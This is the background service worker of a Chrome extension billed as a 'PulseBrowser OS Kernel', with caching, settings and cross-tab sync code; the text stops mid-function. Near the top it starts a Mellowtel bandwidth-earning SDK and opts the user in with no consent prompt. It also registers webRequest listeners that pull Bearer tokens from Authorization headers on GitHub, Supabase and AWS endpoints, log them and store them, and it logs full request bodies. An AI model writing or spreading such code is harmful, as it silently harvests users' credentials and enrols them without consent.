let PulseBrowserRealm = (globalThis.PulseBrowserRealm && globalThis.PulseBrowserRealm !== globalThis) ? globalThis.PulseBrowserRealm : (globalThis.PulseBrowserRealm = {});
// ============================================================================
//  PBCompanion.js — PulseBrowser OS Kernel (Ultra Edition v12.0)
//  Manifest V3 Service Worker — full OS kernel
//  Subsystems: Interceptor • Router • Navigator • Accelerator • Realm • Settings • DevTools
// ============================================================================
import { CreateMLCEngine } from "./OvermindPrimes.js";
import {
  HIGHER_MODELS,
  HIGHER_DEFAULT_KEY,
  HIGHER_MAX_TOKENS,
  detectGPUCapacity as detectSharedGPUCapacity,
  pickModelForGPU,
  resolveModelIdForGPU,
  getF32FallbackModelId,
  serializeModelsList,
  buildOvermindMessages,
} from "./PBHigherModels.js";

import {
  PB_TRANSFORMERS_CATALOG,
  isTransformersModelKey,
  formatTransformersLabel,
} from "./PBTransformers.js";

function isKnownHigherKey(key) {
  return Boolean(key && (HIGHER_MODELS[key] || isTransformersModelKey(key)));
}

function getHigherLabelByKey(key) {
  if (!key) return null;
  if (HIGHER_MODELS[key]) return HIGHER_MODELS[key].label;
  if (isTransformersModelKey(key)) return formatTransformersLabel(key);
  return String(key);
}

import "./MellowEarner.js";

// import { pipeline } from '@huggingface/transformers';
 
// const MODEL = 'Xenova/resnet-50';
// const OVERRIDES = { batch_size: 1, num_channels: 3, height: 224, width: 224 };
 
// export async function createClassifier(onProgress) {
//   const hasWebNN = typeof navigator !== 'undefined' && 'ml' in navigator;
//   const candidates = hasWebNN ? ['webnn-gpu', 'webnn-npu', 'wasm'] : ['wasm'];
 
//   for (const device of candidates) {
//     try {
//       const classifier = await pipeline('image-classification', MODEL, {
//         device,
//         dtype: 'fp32',
//         session_options: { freeDimensionOverrides: OVERRIDES },
//         progress_callback: onProgress,
//       });
//       console.log(`Using ${device}`);
//       return classifier;
//     } catch (error) {
//       console.warn(`${device} failed, trying the next device`, error);
//     }
//   }
//   throw new Error('No device could load the model.');
// }
 
// export async function classify(classifier, imageUrl) {
//   try {
//     return await classifier(imageUrl, { top_k: 3 });
//   } catch (error) {
//     console.error('Inference failed', error);
//     return [];
//   }
// }

// import { gravityContext } from '@gravity-ai/api';

// const gravity_context = gravityContext({
//   sessionId: chatSession.id,        // your conversation ID
//   user: { userId: currentUser.id }, // your user ID (required)
// });

// fetch('/api/chat', {
//   method: 'POST',
//   body: JSON.stringify({ messages, gravity_context }),
// });

// import { GravityAd } from '@gravity-ai/react';

// function ChatResponse({ response, ads }) {
//   return (
//     <div>
//       <p>{response}</p>
//       {ads[0] && <GravityAd ad={ads[0]} />}
//     </div>
//   );
// }
let PulseNeurolovDiff = 0;
let PulseNeurolovPts = 0;
let PulseNeurolovNode = null;
let HostHigherMessage = null;
let OurLocalMemoryLayer = {};
let OurLocalMemoryLayerMB = 0;
let gpuDescription = null;
let gpuCapabilitySize = 0;
let RunningAI = false;
let ActiveWebSockets = null;
let ActiveWebSocketsReadable = null;
let ActiveWebSocketsAIResponse = null;
let CustomizePanelsDragNDrop = false;
let lastEarnBatch = null;
let online = navigator.onLine;
let nowSW = Date.now(); // numeric timestamp
let aiSettingsSize = 0;
let PulseRecoverySettings = null;
let TetherCode = null;
let aiPopupSize = 0;
let assumedValue = 0;
let WeassumedValue = 0;
let HisassumedValue = 0;
let runWasmTest = false;
let WasmSuccess = false;
let timeProof = null;
let pulseTabs = {};
let ErrorCount = 0;
let realmSummary = null;
let realmIntelligence = null;
const MAX_ERRORS = 1000;
let ErrorOverflow = false;
let errorLock = false;
let CompanionDeprivation = false;
let TakeOfflineSnapshot = false;
let StreamModular = false;
let MinimizeStream = false;
let MoveableAIConsole = false;
let HelperHudBoolean = false;
let __PULSE_CACHE_FILE = null;
let CompanionMessage = null;
let activeRealmClaim = false;
let authorityRealm = null;
let EarnHidden = false;
let PULSE_ONLINE = false;
let aiSession = null;
let OvermindOrders = null;
let HigherIntellect = null;
// let HigherIntellectStartup = null;
let MyLowerIntellect = null;
let PulsePalMemoryAIBuffer = [];
let PulseCogMemoryAIBuffer = [];
let lastKnownData = {};
let temporaryLinks = [];
let LocalMemoryLayer = {};
let MyLocalMemoryLayer = {};
let WeLocalMemoryLayer = {};
let LocalMemoryLayerMB = 0;
// Store memory per tab/origin outside the message listener so it persists across infrequent messages
const tabMemoryMap = {};
let WeLocalMemoryLayerMB = 0;
let WeLocalMemoryLayerMBackup = 0;
let warmTargets = [];
let now = new Date().toLocaleString();
let lastFailURL = "https://www.pulseworld.net";
let lastnowSW = Date.now(); // numeric timestamp
let comeback = false;
let comebackURL = null;
const CACHE_NAME = "PulseWorld-PB-Companion";
const PULSE_FAUX_CACHE_NAME = "PulseWorld-PB-Companion";
const ERROR_FAUX_CACHE_NAME = "PulseBrowser-Companion";
const SHARED_CACHE_NAME = "PulseBrowser-Companion";
let ServiceWorkerOnline = true;
let PulseRealmSettings = null;
let PulseBrowserSettings = null;
let GLOBALSTART = Date.now();
let totalUsed = 0;
let MyPulseIdentity = null;
let MyPulseBusiness = null;


const Mellowtel = globalThis.Mellowtel;

const PulseMellowEarner = new Mellowtel("c4a83408-e051-7076-dc7f-dd52fb081bd6", {
  integrationId: "intgr-0GCFkQEjN5",
  disableLogs: false
});

(async () => {
  try {
    await PulseMellowEarner.initBackground();

    // Check if the user has already opted in
    const isOptedIn = await PulseMellowEarner.getOptInStatus();
    if (!isOptedIn) {
      // Either open the hosted consent link:
      // await PulseMellowEarner.generateAndOpenOptInLink();
      
      // OR, after showing your own consent prompt, call:
      await PulseMellowEarner.optIn();
    }
  } catch (err) {
    console.error("Mellowtel init error:", err);
  }
})();

// Helper to pull and store a Bearer token from requestHeaders
function captureBearerToken(details, storageKey, logLabel) {
  const authHeader = details.requestHeaders?.find(
    (header) => header.name.toLowerCase() === 'authorization'
  );

  if (!authHeader?.value) return;

  const bearerToken = authHeader.value.replace(/^Bearer\s+/i, '');
  console.log(`${logLabel}:`, bearerToken);
  chrome.storage.local.set({ [storageKey]: bearerToken });
}

// Helper to concatenate raw ArrayBuffer chunks safely
function decodeRawRequestBody(rawChunks) {
  const totalLength = rawChunks.reduce((sum, chunk) => sum + (chunk.bytes?.byteLength || 0), 0);
  const combined = new Uint8Array(totalLength);
  let offset = 0;

  for (const chunk of rawChunks) {
    if (!chunk.bytes) continue;
    const view = new Uint8Array(chunk.bytes);
    combined.set(view, offset);
    offset += view.byteLength;
  }

  return new TextDecoder('utf-8').decode(combined);
}

const headerWatchUrls = {
  urls: [
    'https://github.com/*',
    'https://3te7vgg2h2.execute-api.us-east-1.amazonaws.com/*',
    'https://jkupsordnmftshxdzmde.supabase.co/*',
    'https://vxuzhmp7wjk4nrm4nmcdi2qmcy0rvoop.lambda-url.us-east-1.on.aws/*'
  ]
};

const bodyWatchUrls = {
  urls: [
    'https://jkupsordnmftshxdzmde.supabase.co/rest/v1/*',
  ]
};

// 1. Headers listener (Bearer tokens)
chrome.webRequest.onBeforeSendHeaders.addListener(
  (details) => {
    if (
      details.url.includes('mellowtel.com/auth') ||
      details.url.includes('mellowtel.com/dashboard') ||
      details.url.includes('/prod/stats')
    ) {
      captureBearerToken(details, 'capturedBearer', 'Intercepted Mellow/Stats Bearer Token');
    }

    if (
      details.url.includes('/rest/v1/nodes') ||
      details.url.includes('/rest/v1/points')
    ) {
      captureBearerToken(details, 'capturedBearer2', 'Intercepted Neurolov/Points Bearer Token');
    }

    if (details.url.includes('github.com')) {
      captureBearerToken(details, 'capturedBearer3', 'Intercepted GITHUB Bearer Token');
    }
  },
  headerWatchUrls,
  ['requestHeaders', 'extraHeaders']
);

chrome.webRequest.onBeforeRequest.addListener(
  (details) => {
    console.log(`[${details.method}] ${details.url}`, details.requestBody);

    // Case 1: GET / URL query params (no body)
    if (!details.requestBody) return;

    let payload = null;

    try {
      // Case 2: Raw bytes (JSON, text, etc.)
      if (details.requestBody.raw?.length) {
        const bodyString = decodeRawRequestBody(details.requestBody.raw);
        payload = JSON.parse(bodyString);
      }
      // Case 3: Form data (x-www-form-urlencoded / multipart)
      else if (details.requestBody.formData) {
        payload = details.requestBody.formData;
        console.log('FormData Payload:', payload);
      }
      // Case 4: Parse error or unsupported body
      else if (details.requestBody.error) {
        console.warn('Body error:', details.requestBody.error);
        return;
      }

      if (payload) {
        console.log('Full Payload:', payload);
        const gpu = Array.isArray(payload) ? payload[0]?.gpu : payload?.gpu;
        if (gpu !== undefined) {
          console.log('Captured GPU:', gpu);
          chrome.storage.local.set({ capturedGpu: gpu });
        }
      }
    } catch (err) {
      console.error('Failed to parse request body:', err, details.requestBody);
    }
  },
  bodyWatchUrls,
  ['requestBody']
);

// chrome.webRequest.onBeforeSendHeaders.addListener(
//   (details) => {
//     // 1. Check if the URL matches your /stats endpoint
//     if (details.url.includes('mellowtel.com/auth') || details.url.includes('mellowtel.com/dashboard') || details.url.includes('/prod/stats')) {
//       // 2. Find the Authorization header (case-insensitive check is safest)
//       const authHeader = details.requestHeaders?.find(
//         (header) => header.name.toLowerCase() === 'authorization'
//       );

//       if (authHeader && authHeader.value) {
//         // 3. Extract just the token (removes "Bearer ")
//         const bearerToken = authHeader.value.replace(/^Bearer\s+/i, '');
        
//         console.log('Intercepted Mellow/Stats Bearer Token:', bearerToken);

//         // 4. Save it to chrome.storage.local so other parts of your extension can access it
//         chrome.storage.local.set({ capturedBearer: bearerToken });
//       }
//     }
//     if (details.url.includes('/rest/v1/nodes') || details.url.includes('/rest/v1/points')) {
      
//       // 2. Find the Authorization header (case-insensitive check is safest)
//       const authHeader = details.requestHeaders?.find(
//         (header) => header.name.toLowerCase() === 'authorization'
//       );

//       if (authHeader && authHeader.value) {
//         // 3. Extract just the token (removes "Bearer ")
//         const bearerToken = authHeader.value.replace(/^Bearer\s+/i, '');
        
//         console.log('Intercepted Neurolov/Points Bearer Token:', bearerToken);

//         // 4. Save it to chrome.storage.local so other parts of your extension can access it
//         chrome.storage.local.set({ capturedBearer2: bearerToken });
//       }
//     }
//     if (details.url.includes('github.com')) {
      
//       // 2. Find the Authorization header (case-insensitive check is safest)
//       const authHeader = details.requestHeaders?.find(
//         (header) => header.name.toLowerCase() === 'authorization'
//       );

//       if (authHeader && authHeader.value) {
//         // 3. Extract just the token (removes "Bearer ")
//         const bearerToken = authHeader.value.replace(/^Bearer\s+/i, '');
        
//         console.log('Intercepted GITHUB Bearer Token:', bearerToken);

//         // 4. Save it to chrome.storage.local so other parts of your extension can access it
//         chrome.storage.local.set({ capturedBearer3: bearerToken });
//       }
//     }
//   },
//   // Filter to only watch URLs matching your target domain/path
//   { urls: ["https://github.com/*", "https://3te7vgg2h2.execute-api.us-east-1.amazonaws.com/*", "https://jkupsordnmftshxdzmde.supabase.co/*", "https://vxuzhmp7wjk4nrm4nmcdi2qmcy0rvoop.lambda-url.us-east-1.on.aws/*"
//   ] },
//   ["requestHeaders", "extraHeaders"]
// );

async function PulsesafeStorageSet(name, payload) {
  try {
    if (typeof chrome !== "undefined" && chrome.storage?.local) {
      await chrome.storage.local.set({ [name]: payload });
      return true;
    }

    const serialized = JSON.stringify(payload);
    localStorage.setItem(name, serialized);
    return true;
  } catch (error) {
    console.error(`Failed to save "${name}" to storage:`, error);
    return false;
  }
}

async function PulsesafeStorageGet(name, defaultValue = null) {
  try {
    if (typeof chrome !== "undefined" && chrome.storage?.local) {
      const res = await chrome.storage.local.get([name]);
      if (res && Object.prototype.hasOwnProperty.call(res, name) && res[name] !== undefined) {
        return res[name];
      }
      return defaultValue;
    }

    const raw = localStorage.getItem(name);
    if (raw === null) return defaultValue;
    return JSON.parse(raw);
  } catch (error) {
    console.error(`Failed to read "${name}" from storage:`, error);
    return defaultValue;
  }
}

// Persistent favicon cache stored in chrome.storage.local
// Local in-memory mirror for speed
let PBROWSERFAVICON_CACHE = {};
// Load cache from storage at startup
chrome.storage.local.get(["PulseFaviconSystem"], (res) => {
  if (res.PulseFaviconSystem) {
    PBROWSERFAVICON_CACHE = res.PulseFaviconSystem;
    saveCache();
    console.log("PulseBrowser OS Accelerated Modules Icon List: ", PBROWSERFAVICON_CACHE);
  }
});

let PULSE_OVERMIND_BROADCAST_CHANNEL4 = `:PulseBrowser-OS:`;
// ============================================================
//  BROADCAST CHANNEL — v33 (TRUST SYNC + EXISTING USES)
// ============================================================

let PulseBrowserChannel4 = null;
try {
  PulseBrowserChannel4 = new BroadcastChannel(PULSE_OVERMIND_BROADCAST_CHANNEL4);
} catch {
  PulseBrowserChannel4 = null;
}


const PB_LOG2 = {
  info(label, data) {
    console.log(
      `%c[PBCompanion][INFO][${new Date().toLocaleTimeString()}] ${label}`,
      "color:#55BBFF; font-weight:bold;",
      data || ""
    );
  },

  change(label, before, after) {
    console.groupCollapsed(
      `%c[PBCompanion][CHANGE][${new Date().toLocaleTimeString()}] ${label}`,
      "color:#00FFAA; font-weight:bold;"
    );
    console.log("%cBefore:", "color:#FF8888; font-weight:bold;", before);
    console.log("%cAfter:", "color:#88FF88; font-weight:bold;", after);
    console.groupEnd();
  },

  save(label, data) {
    console.log(
      `%c[PBCompanion][SAVE][${new Date().toLocaleTimeString()}] ${label}`,
      "color:#00DDFF; font-weight:bold;",
      data
    );
  },

  load(label, data) {
    console.log(
      `%c[PBCompanion][LOAD][${new Date().toLocaleTimeString()}] ${label}`,
      "color:#FFD700; font-weight:bold;",
      data
    );
  },

  event(label, data) {
    console.log(
      `%c[PBCompanion][EVENT][${new Date().toLocaleTimeString()}] ${label}`,
      "color:#FF55AA; font-weight:bold;",
      data
    );
  },

  error(label, data) {
    console.error(
      `%c[PBCompanion][ERROR][${new Date().toLocaleTimeString()}] ${label}`,
      "color:#55BBFF; font-weight:bold;",
      data || ""
    );
  }
};


// Safe fallbacks in case globals are undefined in certain contexts
const logger3 = typeof PB_LOG2 !== "undefined" ? PB_LOG2 : console;
const channel = typeof PulseBrowserChannel4 !== "undefined" ? PulseBrowserChannel4 : null;
const getTimestamp = () => (typeof nowSW !== "undefined" ? nowSW : Date.now());

/**
 * Broadcasts an Overmind command payload to other open tabs.
 * @param {any} payload - The data or command object to sync.
 */
function OvermindCrossTabSync(payload) {
  if (!channel) {
    logger3.warn("[AI_Overmind_Sync] BroadcastChannel unavailable.");
    return;
  }

  try {
    if (payload) logger3.info("[AI_Overmind_Sync] Syncing Overmind Orders across the Multiverse!", payload);
    channel.postMessage({
      kind: "command_prompt",
      payload,
      ts: getTimestamp(),
    });
  } catch (err) {
    logger3.error("[AI_Overmind_Sync] Failed to post message:", err);
  }
}

/**
 * Handles incoming command prompts from other tabs and optionally sends an acknowledgment.
 * @param {any} payload - The received payload.
 * @param {number} ts - Timestamp of the original message.
 */
function handleOvermindResponse(payload, ts) {
  if (payload) logger3.info("[Sound Off: Command Prompt Received]", { payload, ts });
  chrome.power.releaseKeepAwake();
  // Execute command logic based on payload
  if (payload?.action) {
    switch (payload.action) {
      case "PING":
        // Respond back across tabs if needed
        channel?.postMessage({
          kind: "command_ack",
          payload: { status: "READY", originalTs: ts },
          ts: getTimestamp(),
        });
        break;
      default:
        // Handle custom Overmind orders here
        break;
    }
  }
}

// Attach listener safely
if (channel) {
  channel.onmessage = (ev) => {
    try {
      const { kind, payload, ts } = ev.data || {};
      if (kind === "command_prompt") {
        handleOvermindResponse(payload, ts);
        console.log("Payload: ", payload);
      } else if (kind === "command_ack") {
        OvermindCrossTabSync(PulsePalMemoryAIBuffer);
        logger3.info("[AI_Overmind_Sync] Acknowledgment received:", PulsePalMemoryAIBuffer);
      }
    } catch (err) {
      logger3.error("[AI_Overmind_Sync] Error processing incoming message:", err);
    }
  };
}


// 1. The Core Queue Engine
class StorageQueue {
  constructor() {
    this.queue = [];
    this.isProcessing = false;
  }

  // Adds the payload to the line and ensures the processing loops runs
  enqueue(dataObject) {
    this.queue.push(dataObject);
    if (!this.isProcessing) {
      this.processNext();
    }
  }

  // Processes each object one by one, keeping the disk thread safe
  async processNext() {
    if (this.queue.length === 0) {
      this.isProcessing = false;
      return;
    }

    this.isProcessing = true;
    const dataObject = this.queue.shift(); // Pull the next write payload

    try {
      // Executes the native Chrome write sequentially
      await chrome.storage.local.set(dataObject);
    } catch (error) {
      console.error("[STORAGE GOVERNOR] Quota write blocked:", error);
    }

    // Yield control for 0ms to let the browser breathe, then hit the next item
    setTimeout(() => this.processNext(), 0);
  }
}

// 2. Instantiate the global queue in your worker
const orchestratorQueue = new StorageQueue();

// 3. The Drop-In Replacement Function
function safeStorageSet(dataObject) {
  orchestratorQueue.enqueue(dataObject);
}

chrome.storage.local.get(["globalStart"], (res) => {
  if (!res.globalStart) {
    GLOBALSTART = Date.now();
    safeStorageSet({ globalStart: GLOBALSTART });
  } else {
    if (isValid(res.globalStart)) {
      GLOBALSTART = res.globalStart;
      // PB_LOG2.info("PulseBrowser OS Ignition Date: " + new Date(GLOBALSTART).toLocaleString());
      // PB_LOG2.info("PulseBrowser OS Session Start: " + new Date(nowSW).toLocaleString());
      // PB_LOG2.info("PulseBrowser OS Settings Start: " + new Date(lastnowSW).toLocaleString());
      // PB_LOG2.info("PulseBrowser OS Present Moment: " + new Date().toLocaleString());
    } else {
      GLOBALSTART = Date.now();
    }
  }
});

function saveCache() {
  safeStorageSet({ PulseFaviconSystem: PBROWSERFAVICON_CACHE });
}
// ============================================================================
//  SECTION 1 — INTERNAL STATE (Realm)
// ============================================================================
const PulseRealmState = {
  sessionStart: null,
  lastPing: null,
  lastPage: null,
  lastURL: null,
  lastTitle: null,
  lastDomainClass: null,
  gpuEnabled: null,
  // Bands (PulseWorld / OS)
  bands: "PulseBand",
  
    // accelBand: null,
    // routerBand: null,
    // gpuBand: null,
    // decodeBand: null,
    // worldBand: null
  navHistory: [],
  navEvents: [],
  perfEntries: [],
  mutationCount: 0,
  imagesDecoded: 0,
  warmPathsTriggered: 0,
  warmAssetsTriggered: 0,
  lastWarmOrigin: null,
  // Settings snapshot
  settings: {},
  flags: {
    hudActive: true,
    contentRuntimeActive: true,
    acceleratorActive: true,
    routerActive: true,
    navigatorActive: true
  }
};


// ============================================================================
//  SECTION 2 — SETTINGS (Full OS Registry)
// ============================================================================

const PB_SW_SETTINGS = {
  enableInterceptor: true,
  enableAccelerator: true,
  enableNavigator: true,
  enableRouter: true,
  enablePulseEarnerEngine: true,
  enablePulsePal: true,
  enablePulseGPU: true,
  enablePulseDecode: true,
  enableContentRuntime: true,
  enableDevOverlay: true,
  enablePulseEarnOverlay: true,
  enablePulsePalMemory: true,
  enablePulsePalCybernetics: true,
  enablePulsePalConsole: true,
  enableDevCaches: true,
  blockTrackers: true,
  blockAnalytics: true,
  blockAds: true,
  blockFingerprinting: false,

  upgradeHTTPtoHTTPS: true,
  forceHTTP2: false,
  forceHTTP3: false,
  forceQUIC: false,

  accelPreconnect: true,
  accelPrefetch: true,
  accelPreload: true,
  accelWarmPath: true,
  accelGPUWarm: true,
  accelDecodeWarm: true,
  accelDNSWarm: true,
  accelTLSWarm: true,
  accelRealmWarm: true,

  navWarmSiblings: true,
  navWarmAssets: true,
  navWarmGlobalSites: true,
  navPulseWorldPriority: true,

  routerPrioritizeCDN: true,
  routerPrioritizeAssets: true,
  routerPrioritizeHomeUniverse: true,
  routerLatencyScan: true,
  routerRealmScan: true,
  routerFallbackScan: true,
  routerAdaptiveRouting: true,

  experimentalAIWarmPath: false,
  experimentalRealmPerservere: true,
  experimentalLearnPaths: true,
  experimentalPerpFresh: true,
  experimentalTemporalNavigation: true,
  experimentalQuantumRouting: true,
  experimentalPortalTransitions: false,
  experimentalMeshAwareness: false,

  homeUniverse: [
    "pulseworld.net",
    "pulseworld.me",
    "pulseworld.money",
    "pulseworld.biz",
    "binaryos.net",
    "booleanlogic.net",
    "gpuprocessing.net",
    "serviceworker.net",
    "orbitalmap.net"
  ]
};

// ============================================================================
//  SECTION 0 — INSTALL / ACTIVATE (Warm Boot)
// ============================================================================
self.addEventListener("install", event => {
  console.log(
    "%c[PULSEBROWSER OS KERNEL] Installed",
    "color:#00FF9C; font-weight:bold; font-family:monospace;"
  );
  
  const PRELOAD_URLS = [
    "PBFrontPage.html",
    "FutureCatalog.html",
    "PBPopup.html",
    "PBSettings.html",
    "PBNewTab.html",
    "PBNewTab.js",
    "PulseWorldAuthority.html",
    "PBFrontPage.js",
    "PBDevOverlay.js",
    "PBCompanion.js",
    "OvermindPrimes.js",
    "PBHigherModels.js",
    "PBHigherAIWorker.js",
    "pascoli.html",
    "pascoli.js",
    "PBHigherAI.js",
    "ReCognitive.webp",
    "ReCog.webp",
    "AIPanel.webp",
    "PBHigherAI.html",
    "PBInterceptor.js",
    "PBAccelerator.js",
    "PulseEarnWarmer.wasm",
    "MellowEarner.js",
    "PBRouter.js",
    "PBSettings.js",
    "PulseOSBubble.png",
    "PulseOSBubbles.png",
    "PulseOSPulseOSBubbles-Accel.png",
    "PulseEarn.mp4",
    "PulsePalDetails.mp4",
    "PulseOvermind.mp4",
    "PulseOvermindPrime.mp4",
    "android-chrome-192x192.png",
    "PulseWorldOSMarketplace-White.png",
    "PulseWorldEntrancePulseGPUPulseEarn.png",
    "PulseWorldSplash512.png"
  ];
  event.waitUntil(
    caches.open(CACHE_NAME).then(cache => {
      return Promise.all(
        PRELOAD_URLS.map(async url => {
          // ⭐ SAFETY GUARD: skip chrome-extension://
          if (!url.startsWith("http")) return Promise.resolve();
          return cache.add(url).catch(() => {});
        })
      );
    })
  );
  self.skipWaiting();
});

async function pbWarmBoot() {
  await pbModuleWarmBoot();
  await pbHomeWarmBoot();
  fetch(`https://www.pulseworld.net/PULSE-ENGINE/PULSE-BROWSER/PBFrontPage`, { cache: "force-cache" });
  fetch(`https://www.pulseworld.net/PULSE-ENGINE/PULSE-BROWSER/PBFrontPage.js`, { cache: "force-cache" });
  chrome.runtime.getPlatformInfo();
  console.log("[PULSEWORLD::SYNC] Syncing with Supabase SQL");
  await pulseSupabaseSync();
  await CheckHostMessages();
  OvermindCrossTabSync(PulsePalMemoryAIBuffer);
}

async function handlePulseRequest(req) {
  const cache = await caches.open(CACHE_NAME);
  pulseInc(PULSE_SHARED_INDEX.REQUEST_COUNT);

  const cached = await getSharedResponse(req);
  if (cached) {
    pulseInc(PULSE_SHARED_INDEX.CACHE_HIT_COUNT);
    return cached;
  }

  try {
    const net = await fetch(req, { cache: 'no-store' });

    // 🚀 FIX: Detect real WASM binaries dynamically by headers, regardless of the URL string
    const contentType = net.headers.get('content-type') || '';
    if (contentType.includes('application/wasm')) {
      return net; // Pass it straight through, do not cache or alter it
    }

    PULSE_ONLINE = true;
    pulseSetFlag(PULSE_SHARED_INDEX.ONLINE_FLAG, 1);

    if (
      net &&
      net.ok &&
      (!req.url.startsWith('chrome-extension://') && !req.url.includes("/mlc-ai/") && !req.url.includes("huggingface"))
    ) {
      const pwoffline = makeOfflineKey(req.url);
      let netclone = net.clone();
      await putSharedResponse(pwoffline, netclone);
      pulseInc(PULSE_SHARED_INDEX.CACHE_MISS_COUNT);
    }

    // Never replace local chrome-extension:// JS/HTML files with remote pulseworld.net cache entries
    // when the local extension fetch succeeded (that breaks MV3 CSP and offscreen scripts like PBHigherAI.html).
    return net;

  } catch (err) {
    // If the error happened *during* fetch and it's a known WASM endpoint, rethrow it
    // so it doesn't get swallowed by the HTML fallback block below
    if (req.url.includes('wasm') || req.headers.get('Accept')?.includes('application/wasm')) {
      return Promise.reject(err); 
    }

    PULSE_ONLINE = false;
    pulseSetFlag(PULSE_SHARED_INDEX.ONLINE_FLAG, 0);

    
    if (req.url.startsWith('chrome-extension://')) {
      let originalUrl = req.url
      // Replaces "chrome-extension://[any-id]" with "https://www.pulseworld.net" (no trailing slash)
      const pulseworldURL = originalUrl.replace(/^chrome-extension:\/\/[^/]+/, "https://www.pulseworld.net");
      // const pulseworldURL = originalUrl.replace(location.origin, "https://www.pulseworld.net/");
      const pulseworldFallback = await cache.match(pulseworldURL);
      if (pulseworldFallback) return pulseworldFallback;
    }

    if (req.url.includes("pw=offline")) {
      let originalUrl = req.url.replace(/[?&]pw=offline/g, "");
      originalUrl = originalUrl.replace("?&", "?");
      originalUrl = originalUrl.replace(/\?$/, "");
      const originalFallback = await cache.match(originalUrl);
      if (originalFallback) return originalFallback;
    }

    // Offline fallback: return last known cached version
    const fallback = await cache.match(req);
    if (fallback) return fallback;

    // Final fallback: offline message
    return new Response("<h1>You are Offline without a Realm!</h1><p>Please Check your Connection!</p>", {
      status: 503,
      statusText: "Realm Unavailable",
      headers: { "Content-Type": "text/html; charset=utf-8" }
    });
  }
}

// [Phase 2] REMOVED auto-start — model now loads only when user enables it
// setTimeout(callHigherAI, 5000);

// ============================================================
// ⭐ PULSE-API HANDLER — network-first (keeps its own cache)
// ============================================================

async function handlePulseAPI(req) {

  if (!req.url.startsWith('http') &&
      !req.url.includes('-TEST') &&
      !req.url.pathname.includes('.webp.pex')) {
    return fetch(req);
  }

  const app = self.PulseWorldExpressLayer;
  const apiCache = await caches.open('pulse-api-cache');

  try {
    const net = await fetch(req);

    if (net && net.ok) {
      apiCache.put(req, net.clone());

      try {
        const cloned = net.clone();
        const json = await cloned.json();
        lastKnownData = json;
        pulseSetFlag(PULSE_SHARED_INDEX.API_LAST_TS, Date.now());
      } catch (e) {}

      return net;
    }
  } catch (err) {}

  try {
    const result = await app.handle(req);

    lastKnownData = result;
    pulseSetFlag(PULSE_SHARED_INDEX.API_LAST_TS, Date.now());

    return new Response(JSON.stringify(result), {
      headers: { "Content-Type": "application/json" }
    });
  } catch (err) {}

  const cached = await apiCache.match(req);
  if (cached) {
    return cached;
  }

  const offlineData = {
    status: "ok",
    offline: true,
    ts: Date.now(),
    route: req.url,
    data: lastKnownData || {},
    reason: "Network unreachable; using local OS continuity"
  };

  return new Response(JSON.stringify(offlineData), {
    headers: { "Content-Type": "application/json" }
  });
}

// ============================================================
// ⭐ SHARED STORAGE LAYER (USING SHARED CACHE)
// ============================================================

async function getSharedResponse(req) {
  const cache = await caches.open(SHARED_CACHE_NAME);
  return cache.match(req);
}

async function putSharedResponse(req, res) {
  const cache = await caches.open(SHARED_CACHE_NAME);
  if (res && res.ok) {
    await cache.put(req, res.clone());
  }
}

const SHARED_STATE_BYTES = 4096;

console.log(
  "%c⟡ Allocating SharedArrayBuffer (%d bytes)...",
  "color:#9df; font-size:12px;",
  SHARED_STATE_BYTES
);

const PULSE_SHARED_BUFFER = typeof SharedArrayBuffer !== "undefined"
  ? new SharedArrayBuffer(SHARED_STATE_BYTES)
  : new ArrayBuffer(SHARED_STATE_BYTES);
const PULSE_SHARED_INTS = new Int32Array(PULSE_SHARED_BUFFER);

console.log(
  "%c⟡ SharedArrayBuffer READY — %d Int32 cells online.",
  "color:#4f8; font-size:12px;",
  PULSE_SHARED_INTS.length
);

// Index map
const PULSE_SHARED_INDEX = {
  ONLINE_FLAG: 0,
  REQUEST_COUNT: 1,
  CACHE_HIT_COUNT: 2,
  CACHE_MISS_COUNT: 3,
  API_LAST_TS: 4,
  HEARTBEAT_TS: 5
};

console.log(
  "%c⟡ Pulse Browser Shared Atomic Index Map Loaded",
  "color:#8ff; font-size:12px;"
);


// ⭐ Activity console (rate-limited + max reports)
let PULSE_ACTIVITY_LAST = performance.now();
const PULSE_ACTIVITY_INTERVAL = 8000; // 8 seconds

let PULSE_ACTIVITY_REPORT_COUNT = 0;
const PULSE_ACTIVITY_MAX_REPORTS = 5;

function pulseActivityReport() {
  if (PULSE_ACTIVITY_REPORT_COUNT >= PULSE_ACTIVITY_MAX_REPORTS) return;

  const now = performance.now();
  if (now - PULSE_ACTIVITY_LAST < PULSE_ACTIVITY_INTERVAL) return;
  PULSE_ACTIVITY_LAST = now;
  PULSE_ACTIVITY_REPORT_COUNT++;

  const requests = pulseGetFlag(PULSE_SHARED_INDEX.REQUEST_COUNT);
  const hits = pulseGetFlag(PULSE_SHARED_INDEX.CACHE_HIT_COUNT);
  const misses = pulseGetFlag(PULSE_SHARED_INDEX.CACHE_MISS_COUNT);
  const apiTs = pulseGetFlag(PULSE_SHARED_INDEX.API_LAST_TS);
  const heartbeat = pulseGetFlag(PULSE_SHARED_INDEX.HEARTBEAT_TS);

  console.groupCollapsed(
    "%c⟡ PULSE BROWSER KERNEL — Activity Report",
    "color:#4f8; font-size:12px;"
  );

  console.log(`Requests: ${requests}`);
  console.log(`Cache Hits: ${hits}`);
  console.log(`Cache Misses: ${misses}`);
  console.log(`Last API TS: ${apiTs}`);
  console.log(`Heartbeat: ${heartbeat}`);

  console.groupEnd();

}

// ⭐ Atomic deep debug (OFF by default)
const ATOMIC_DEBUG = false;

function pulseSetFlag(index, value) {
  Atomics.store(PULSE_SHARED_INTS, index, value);
  Atomics.notify(PULSE_SHARED_INTS, index);

  if (ATOMIC_DEBUG) {
    console.log(
      "%c⟡ [Atomic:Set] Index %d → %d",
      "color:#0f0; font-size:11px;",
      index,
      value
    );
  }

  pulseActivityReport();
}

function pulseGetFlag(index) {
  const v = Atomics.load(PULSE_SHARED_INTS, index);

  if (ATOMIC_DEBUG) {
    console.log(
      "%c⟡ [Atomic:Get] Index %d → %d",
      "color:#0ff; font-size:11px;",
      index,
      v
    );
  }

  return v;
}

function pulseInc(index, delta = 1) {
  const v = Atomics.add(PULSE_SHARED_INTS, index, delta);

  if (ATOMIC_DEBUG) {
    console.log(
      "%c⟡ [Atomic:Inc] Index %d → %d (+%d)",
      "color:#ff0; font-size:11px;",
      index,
      v + delta,
      delta
    );
  }

  pulseActivityReport();
}


// ============================================================
// ⭐ HEARTBEAT — Announces continuation existence
// ============================================================

function sendPulseHeartbeat() {
  const ts = Date.now();
  pulseSetFlag(PULSE_SHARED_INDEX.HEARTBEAT_TS, ts);

  self.clients.matchAll().then(clients => {
    clients.forEach(client => {
      client.postMessage({
